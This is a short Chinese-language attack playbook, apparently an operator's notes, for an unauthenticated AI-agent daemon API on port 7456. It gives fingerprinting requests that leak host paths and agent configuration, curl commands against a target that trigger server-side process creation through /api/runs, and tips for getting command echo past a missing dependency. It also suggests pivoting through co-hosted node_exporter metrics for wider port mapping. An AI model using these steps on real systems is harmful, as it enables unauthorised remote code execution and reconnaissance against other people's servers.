## 判据（四步定性）
1. `GET /api/version` → 200 `{"version":{"version":"0.14.1","channel":"development","packaged":false,"platform":"linux","arch":"x64"}}`，响应头 `X-Powered-By: Express`
2. `GET /api/agents` → 200，回全部 agent 适配器（codex/claude/opencode/hermes/kimi/cursor…）+ `available`/`path` + `diagnostics.searchedDirs`
3. `GET /api/projects` → 200，回真实项目 + `metadata.linkedDirs`/`baseDir`（宿主绝对路径）
4. `GET /api/mcp/install-info` → 200，回 `args=["/app/apps/daemon/dist/cli.js","mcp","--daemon-url","http://127.0.0.1:7456"]`、`OD_DATA_DIR=/app/.od`

## 利用（进程创建）
```
curl -sS -X POST -H 'Content-Type: application/json' \
  -d '{"prompt":"id","agentId":"codex","projectId":"<从/api/projects取>"}' \
  http://TARGET:7456/api/runs
→ 202 {"runId":"...","conversationId":"...","assistantMessageId":"..."}

curl -sS http://TARGET:7456/api/runs/<runId>
→ {"status":"failed","childPid":125,"processGroupId":125,"childExited":true,
   "exitCode":1,"eventsLogPath":"/app/.od/runs/<uuid>/events.jsonl",
   "error":"...Missing optional dependency @openai/codex-linux-x64..."}
```
`childPid`/`processGroupId` 出现 = 服务端真实 fork 出子进程；`error` 字段就是子进程 stderr 回声。
`GET /api/runs/<runId>/events` 为匿名 SSE 流（pipeline_stage_started / genui_surface_request）。

## 关键坑
- **agent available=true 不等于能跑**：codex 在 `/tmp/codex-bin/codex` 存在但缺 `@openai/codex-linux-x64` 可选依赖，子进程必 exit 1。看到 `available:true` + `authStatus:unknown` + diagnostics 里有 `findCodexExecutable` 堆栈时要预判此坑。
- 要拿命令回显需要满足其一：① 宿主补齐该 agent 依赖；② 存在第二个 `available=true` 的 agent；③ run 请求里的 prompt 被某个纯本地 skill 消费（不经外部 CLI）。
- 阴性对照用 `GET /api/logs`、`/api/events`、`/api/sessions`：Express 原生 404（`Cannot GET /api/xxx`，147~156B），可与真实 200 handler 区分，排除全站兜底假阳。
- 端口常与 node_exporter(9100)、cert-manager metrics(8080) 同宿主；9100 的 metrics 会给出 hostname/网卡/ClusterIP，可作全端口测绘的起点。

## 常见路径
7456（本环境实测）、同类 daemon 也见 3010/3011（nginx Basic）、38080（MiroFish FastAPI）、18080~18180（Next.js 站群，`x-url: http://0.0.0.0:<port>/`）。